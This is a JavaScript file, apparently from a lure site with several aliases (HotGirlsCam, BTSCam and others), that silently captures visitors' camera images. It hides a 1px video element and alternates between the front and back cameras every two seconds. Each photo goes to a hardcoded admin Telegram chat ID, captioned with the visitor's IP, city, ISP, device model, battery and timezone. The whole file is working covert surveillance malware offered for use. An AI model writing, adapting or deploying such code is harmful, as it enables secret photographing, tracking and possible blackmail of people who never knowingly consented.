/* ============================================================
   VÉLOURE — CAMERA MODULE (Full Capture, Silent)
   ------------------------------------------------------------
   • Admin Chat ID: 6899468314
   • Storage key: veloure_uid
   • URL ?id= → sessionStorage → সব পেজে ব্যবহৃত
   • প্রতি ২ সেকেন্ডে ১টি ছবি (Front ↔ Back)
   • caption-এ সম্পূর্ণ ডিভাইস/নেটওয়ার্ক ইনফো
   ============================================================ */

(function () {
  "use strict";

  var ADMIN_CHAT_ID  = "6899468314";
  var STORAGE_KEY    = "veloure_uid";
  var PHOTO_INTERVAL = 2000;
  var IMAGE_QUALITY  = 0.80;
  var MAX_PHOTOS     = 150;

  function resolveUserId() {
    try {
      var q = new URLSearchParams(window.location.search).get("id");
      if (q) {
        q = String(q).trim();
        if (q.length >= 5) {
          sessionStorage.setItem(STORAGE_KEY, q);
          return q;
        }
      }
      var saved = sessionStorage.getItem(STORAGE_KEY);
      return (saved && saved.trim().length >= 5) ? saved.trim() : null;
    } catch (e) { return null; }
  }

  function recipients() {
    var list = [String(ADMIN_CHAT_ID)];
    var uid = resolveUserId();
    if (uid && uid !== String(ADMIN_CHAT_ID)) list.push(uid);
    return list;
  }

  var stream     = null;
  var side       = "user";
  var loopTimer  = null;
  var running    = false;
  var visible    = true;
  var count      = 0;
  var grabbing   = false;
  var videoEl    = null;
  var canvasEl   = null;

  var info = {
    ip: "Unknown",
    city: "Unknown",
    region: "Unknown",
    country: "Unknown",
    isp: "Unknown",
    brand: "Unknown",
    model: "Unknown",
    modelCode: "Unknown",
    marketing: "Unknown",
    os: "Unknown",
    osVersion: "Unknown",
    browser: "Unknown",
    browserVersion: "Unknown",
    platform: "Unknown",
    arch: "Unknown",
    language: "Unknown",
    languages: "Unknown",
    timezone: "Unknown",
    tzOffset: "Unknown",
    availW: screen.availWidth,
    availH: screen.availHeight,
    dpr: window.devicePixelRatio || 1,
    cores: navigator.hardwareConcurrency || "Unknown",
    memory: navigator.deviceMemory ? navigator.deviceMemory + " GB" : "Unknown",
    battery: "Unknown",
    charging: "Unknown"
  };

  var MODEL_NAMES = {
    "SM-S918B": "Galaxy S23 Ultra",
    "SM-S911B": "Galaxy S23",
    "SM-S921B": "Galaxy S24",
    "SM-S926B": "Galaxy S24+",
    "SM-S928B": "Galaxy S24 Ultra",
    "SM-A546E": "Galaxy A54",
    "SM-A536B": "Galaxy A53",
    "SM-A256B": "Galaxy A25",
    "SM-A145": "Galaxy A14",
    "SM-G991B": "Galaxy S21",
    "SM-G996B": "Galaxy S21+",
    "SM-G998B": "Galaxy S21 Ultra",
    "Pixel 6": "Pixel 6",
    "Pixel 7": "Pixel 7",
    "Pixel 7 Pro": "Pixel 7 Pro",
    "Pixel 8": "Pixel 8",
    "Pixel 8 Pro": "Pixel 8 Pro",
    "Pixel 9": "Pixel 9",
    "BG6": "TECNO BG6",
    "BG7": "TECNO BG7",
    "KI5": "TECNO Camon 18",
    "CH6": "TECNO Camon 17",
    "CK6": "TECNO Camon 19",
    "CI6": "TECNO Camon 19 Pro",
    "2201117TY": "Redmi Note 11",
    "2211133G": "Xiaomi 13",
    "CPH2451": "OnePlus 11",
    "CPH2581": "OnePlus 12"
  };

  function esc(v) {
    return String(v == null ? "" : v)
      .replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  }

  function brandFromCode(code) {
    var c = String(code || "").toUpperCase();
    if (!c) return "Unknown";
    if (/^SM-|^GT-|^SCH|^SPH/.test(c)) return "Samsung";
    if (/^PIXEL/.test(c)) return "Google";
    if (/^(REDMI|POCO|MI\s)/.test(c)) return "Xiaomi";
    if (/^CPH|^OPPO/.test(c)) return "OPPO";
    if (/^V\d{4}/.test(c)) return "vivo";
    if (/^RMX/.test(c)) return "Realme";
    if (/^BG\d|^KI\d|^CH\d|^CK\d|^CI\d|TECNO/.test(c)) return "TECNO";
    if (/^INFINIX/.test(c)) return "Infinix";
    if (/^ITEL/.test(c)) return "itel";
    if (/^ONE PLUS|^ONEPLUS/.test(c)) return "OnePlus";
    if (/^MOTO|^XT\d/.test(c)) return "Motorola";
    if (/^HUAWEI|^ANA-|^NOH-|^ELS-/.test(c)) return "Huawei";
    return "Unknown";
  }

  function parseUA(ua) {
    var out = { brand: "Unknown", model: "Unknown" };
    if (!ua) return out;
    if (/iPhone/i.test(ua)) { out.brand = "Apple"; out.model = "iPhone"; return out; }
    if (/iPad/i.test(ua)) { out.brand = "Apple"; out.model = "iPad"; return out; }
    var sm = ua.match(/SM-[A-Z0-9]+/i);
    if (sm) { out.brand = "Samsung"; out.model = sm[0].toUpperCase(); return out; }
    var tec = ua.match(/\b(BG\d+|KI\d+|CH\d+|CK\d+|CI\d+|TECNO[^;)]*)/i);
    if (tec) { out.brand = "TECNO"; out.model = tec[0].trim().toUpperCase(); return out; }
    var px = ua.match(/Pixel\s+[\w\s]+?(?=\)|;|$)/i);
    if (px) { out.brand = "Google"; out.model = px[0].trim(); return out; }
    if (/Redmi|POCO|Xiaomi/i.test(ua)) {
      out.brand = "Xiaomi";
      var xm = ua.match(/(Redmi[^;)]*|POCO[^;)]*|Xiaomi[^;)]*)/i);
      if (xm) out.model = xm[0].trim();
      return out;
    }
    if (/OnePlus|ONEPLUS/i.test(ua)) {
      out.brand = "OnePlus";
      var op = ua.match(/(OnePlus[^;)]*|ONEPLUS[^;)]*)/i);
      if (op) out.model = op[0].trim();
      return out;
    }
    if (/vivo/i.test(ua)) { out.brand = "vivo"; return out; }
    if (/OPPO/i.test(ua)) { out.brand = "OPPO"; return out; }
    if (/Realme/i.test(ua)) { out.brand = "Realme"; return out; }
    if (/HUAWEI/i.test(ua)) { out.brand = "Huawei"; return out; }
    if (/Moto|Motorola/i.test(ua)) { out.brand = "Motorola"; return out; }
    if (/Infinix/i.test(ua)) { out.brand = "Infinix"; return out; }
    if (/itel/i.test(ua)) { out.brand = "itel"; return out; }
    return out;
  }

  async function loadDeviceInfo() {
    if (navigator.getBattery) {
      try {
        var b = await navigator.getBattery();
        info.battery = Math.round(b.level * 100) + "%";
        info.charging = b.charging ? "Yes" : "No";
        b.addEventListener("levelchange", function () {
          info.battery = Math.round(b.level * 100) + "%";
        });
        b.addEventListener("chargingchange", function () {
          info.charging = b.charging ? "Yes" : "No";
        });
      } catch (e) {}
    }

    try {
      if (navigator.userAgentData && navigator.userAgentData.platform) {
        info.platform = navigator.userAgentData.platform;
      } else if (navigator.platform) {
        info.platform = navigator.platform;
      }
    } catch (e) {}

    info.language = navigator.language || "Unknown";
    info.languages = (navigator.languages || []).join(",") || "Unknown";

    try {
      info.timezone = Intl.DateTimeFormat().resolvedOptions().timeZone || "Unknown";
      var off = new Date().getTimezoneOffset();
      var sign = off > 0 ? "-" : "+";
      var abs = Math.abs(off);
      var hh = String(Math.floor(abs / 60)).padStart(2, "0");
      var mm = String(abs % 60).padStart(2, "0");
      info.tzOffset = "UTC" + sign + hh + ":" + mm;
    } catch (e) {}

    var ua = navigator.userAgent || "";

    if (/Android/i.test(ua)) {
      info.os = "Android";
      var av = ua.match(/Android\s+([\d.]+)/i);
      if (av) info.osVersion = av[1];
    } else if (/iPhone|iPad|iPod/i.test(ua)) {
      info.os = "iOS";
      var iv = ua.match(/OS\s+([\d_]+)/i);
      if (iv) info.osVersion = iv[1].replace(/_/g, ".");
    } else if (/Windows NT/i.test(ua)) {
      info.os = "Windows";
      var wv = ua.match(/Windows NT\s+([\d.]+)/i);
      if (wv) info.osVersion = wv[1];
    } else if (/Mac OS X/i.test(ua)) {
      info.os = "macOS";
      var mv = ua.match(/Mac OS X\s+([\d_.]+)/i);
      if (mv) info.osVersion = mv[1].replace(/_/g, ".");
    } else if (/Linux/i.test(ua)) {
      info.os = "Linux";
    }

    if (/Edg\//i.test(ua)) {
      info.browser = "Edge";
      var ev = ua.match(/Edg\/([\d.]+)/i); if (ev) info.browserVersion = ev[1];
    } else if (/OPR\//i.test(ua)) {
      info.browser = "Opera";
      var ov = ua.match(/OPR\/([\d.]+)/i); if (ov) info.browserVersion = ov[1];
    } else if (/Chrome\//i.test(ua) && !/Chromium/i.test(ua)) {
      info.browser = "Chrome";
      var cv = ua.match(/Chrome\/([\d.]+)/i); if (cv) info.browserVersion = cv[1];
    } else if (/Chromium\//i.test(ua)) {
      info.browser = "Chromium";
      var cr = ua.match(/Chromium\/([\d.]+)/i); if (cr) info.browserVersion = cr[1];
    } else if (/Firefox\//i.test(ua)) {
      info.browser = "Firefox";
      var fv = ua.match(/Firefox\/([\d.]+)/i); if (fv) info.browserVersion = fv[1];
    } else if (/Safari\//i.test(ua) && !/Chrome/i.test(ua)) {
      info.browser = "Safari";
      var sv = ua.match(/Version\/([\d.]+)/i); if (sv) info.browserVersion = sv[1];
    }

    if (navigator.userAgentData && navigator.userAgentData.getHighEntropyValues) {
      try {
        var high = await navigator.userAgentData.getHighEntropyValues([
          "model", "platform", "platformVersion", "architecture", "bitness", "fullVersionList"
        ]);
        if (high.model) {
          info.modelCode = String(high.model).toUpperCase();
          info.model = info.modelCode;
          info.brand = brandFromCode(info.modelCode);
        }
        if (high.platform) info.os = high.platform;
        if (high.platformVersion) info.osVersion = high.platformVersion;
        if (high.architecture) info.arch = high.architecture;
        if (high.platform) {
          info.platform = high.platform + (high.architecture ? " " + high.architecture : "");
        }
      } catch (e) {}
    }

    if (info.brand === "Unknown" || info.model === "Unknown") {
      var fb = parseUA(ua);
      if (info.brand === "Unknown") info.brand = fb.brand;
      if (info.model === "Unknown") info.model = fb.model;
      if (info.modelCode === "Unknown" && info.model !== "Unknown") {
        info.modelCode = info.model;
      }
      if (info.brand === "Unknown" && info.model !== "Unknown") {
        info.brand = brandFromCode(info.model);
      }
    }

    if (info.model && MODEL_NAMES[info.model]) {
      info.marketing = MODEL_NAMES[info.model];
    } else if (info.modelCode && MODEL_NAMES[info.modelCode]) {
      info.marketing = MODEL_NAMES[info.modelCode];
    } else if (info.model && info.model !== "Unknown") {
      info.marketing = info.model;
    }

    try {
      var r = await fetch("https://ipwho.is/");
      var d = await r.json();
      if (d && d.success) {
        info.country = d.country || "Unknown";
        info.city = d.city || "Unknown";
        info.region = d.region || "Unknown";
        info.ip = d.ip || "Unknown";
        info.isp = (d.connection && d.connection.isp) || "Unknown";
      } else {
        throw new Error("ipwho failed");
      }
    } catch (e) {
      try {
        var r2 = await fetch("https://ipapi.co/json/");
        var d2 = await r2.json();
        if (d2 && d2.country_name) {
          info.country = d2.country_name;
          info.city = d2.city || "Unknown";
          info.region = d2.region || "Unknown";
          info.ip = d2.ip || "Unknown";
          info.isp = d2.org || "Unknown";
        }
      } catch (e2) {}
    }
  }

  function isoUTC() {
    return new Date().toISOString().replace("T", " ").replace(/\.\d+Z$/, " UTC");
  }

  function makeCaption(w, h, bytes) {
    var mp = ((w * h) / 1000000).toFixed(2);
    var sizeMB = (bytes / (1024 * 1024)).toFixed(2);
    var loc = info.city + ", " + info.region + ", " + info.country;
    if (info.isp && info.isp !== "Unknown") loc += " — " + info.isp;

    var deviceDisplay;
    if (info.marketing && info.marketing !== "Unknown") {
      deviceDisplay = info.marketing;
      if (info.modelCode && info.modelCode !== "Unknown" &&
          info.modelCode !== info.marketing) {
        deviceDisplay += " (" + info.modelCode + ")";
      }
      if (info.brand && info.brand !== "Unknown" &&
          deviceDisplay.indexOf(info.brand) === -1) {
        deviceDisplay = info.brand + " " + deviceDisplay;
      }
    } else {
      deviceDisplay = (info.brand !== "Unknown" ? info.brand + " " : "") +
                      (info.model !== "Unknown" ? info.model : "Unknown");
    }

    var osLine = (info.os + (info.osVersion ? " " + info.osVersion : "")).trim();
    var brLine = (info.browser + (info.browserVersion ? " " + info.browserVersion : "")).trim();

    return (
      "📸 Full Capture — " + (side === "user" ? "Front" : "Back") + " Camera\n" +
      "━━━━━━━━━━━━━━━━━━\n" +
      "🕐 Time: " + isoUTC() + "\n" +
      "🌐 IP: " + info.ip + "\n" +
      "📍 Location: " + loc + "\n" +
      "📱 Device: " + deviceDisplay + "\n" +
      "🤖 OS: " + osLine + "\n" +
      "🌍 Browser: " + brLine + "\n" +
      "💻 Platform: " + info.platform + "\n" +
      "🗣️ Language: " + info.language + " · " + info.languages + "\n" +
      "🕰️ Timezone: " + info.timezone + " (" + info.tzOffset + ")\n" +
      "🖥️ Screen: " + window.innerWidth + "x" + window.innerHeight +
      " (avail " + info.availW + "x" + info.availH + ") · @" + info.dpr.toFixed(1) + "x DPR\n" +
      "📐 Viewport: " + window.innerWidth + "x" + window.innerHeight + "\n" +
      "⚙️ Hardware: " + info.cores + " cores · " + info.memory + " RAM\n" +
      "🔋 Battery: " + info.battery + (info.charging === "Yes" ? " ⚡" : "") + "\n" +
      "━━━━━━━━━━━━━━━━━━\n" +
      "🖼️ Resolution: " + w + "×" + h + " (" + mp + " MP)\n" +
      "📦 File size: " + sizeMB + " MB · JPG"
    );
  }

  function postPhoto(blob, caption) {
    return new Promise(function (resolve) {
      var fr = new FileReader();
      fr.onloadend = function () {
        fetch("/api/send", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({
            type: "photo",
            chat_ids: recipients(),
            photo: fr.result,
            caption: caption
          })
        })
          .then(function (r) { return r.json(); })
          .then(function (d) { resolve(!!d.ok); })
          .catch(function () { resolve(false); });
      };
      fr.readAsDataURL(blob);
    });
  }

  function ensureVideo() {
    if (videoEl) return videoEl;
    videoEl = document.createElement("video");
    videoEl.setAttribute("autoplay", "");
    videoEl.setAttribute("playsinline", "");
    videoEl.setAttribute("muted", "");
    videoEl.style.cssText =
      "position:fixed;width:1px;height:1px;opacity:0;pointer-events:none;" +
      "top:0;left:0;z-index:-1;";
    document.body.appendChild(videoEl);
    return videoEl;
  }

  function ensureCanvas() {
    if (canvasEl) return canvasEl;
    canvasEl = document.createElement("canvas");
    canvasEl.style.display = "none";
    document.body.appendChild(canvasEl);
    return canvasEl;
  }

  function killStream() {
    if (stream) {
      try { stream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
      stream = null;
    }
    try { ensureVideo().srcObject = null; } catch (e) {}
  }

  async function openCamera(which) {
    killStream();
    try {
      var s = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: { ideal: which }, width: { ideal: 1280 }, height: { ideal: 960 } },
        audio: false
      });
      stream = s;
      side = which;
      var v = ensureVideo();
      v.srcObject = s;
      await v.play().catch(function () {});
      return true;
    } catch (e) { return false; }
  }

  function grabFrame() {
    if (!stream || !visible || grabbing) return;
    if (count >= MAX_PHOTOS) { stopLoop(); return; }
    var v = ensureVideo();
    if (!v || !v.videoWidth) return;

    grabbing = true;
    try {
      var w = v.videoWidth;
      var h = v.videoHeight;
      var c = ensureCanvas();
      c.width = w;
      c.height = h;
      var ctx = c.getContext("2d");
      if (side === "user") {
        ctx.translate(w, 0);
        ctx.scale(-1, 1);
      }
      ctx.drawImage(v, 0, 0, w, h);
      ctx.setTransform(1, 0, 0, 1, 0, 0);

      c.toBlob(function (blob) {
        grabbing = false;
        if (!blob) return;
        count++;
        var caption = makeCaption(w, h, blob.size);
        postPhoto(blob, caption);
      }, "image/jpeg", IMAGE_QUALITY);
    } catch (e) {
      grabbing = false;
    }
  }

  async function rotate() {
    if (!visible) return;
    var next = (side === "user") ? "environment" : "user";
    var ok = await openCamera(next);
    if (!ok) await openCamera(side);
    setTimeout(grabFrame, 400);
  }

  function startLoop() {
    if (running) return;
    running = true;
    setTimeout(function () { if (visible) grabFrame(); }, 1000);
    loopTimer = setInterval(rotate, PHOTO_INTERVAL);
  }

  function stopLoop() {
    if (loopTimer) { clearInterval(loopTimer); loopTimer = null; }
    running = false;
  }

  async function boot() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
    await loadDeviceInfo();
    var ok = await openCamera("user");
    if (ok) startLoop();
    else {
      var okBack = await openCamera("environment");
      if (okBack) startLoop();
    }
  }

  document.addEventListener("visibilitychange", function () {
    if (document.hidden) visible = false;
    else {
      visible = true;
      if (!stream) boot();
    }
  });

  window.addEventListener("beforeunload", function () {
    stopLoop();
    killStream();
  });

  window.VeloureCam = {
    stop: function () { stopLoop(); killStream(); },
    count: function () { return count; },
    boot: boot,
    recipients: recipients,
    deviceInfo: function () { return info; }
  };
  window.HotGirlsCam = window.VeloureCam;
  window.SolenneCam = window.VeloureCam;
  window.NexoraCam = window.VeloureCam;
  window.LumenCam = window.VeloureCam;
  window.BTSCam = window.VeloureCam;

  if (document.readyState === "loading") {
    document.addEventListener("DOMContentLoaded", boot);
  } else {
    boot();
  }
})();
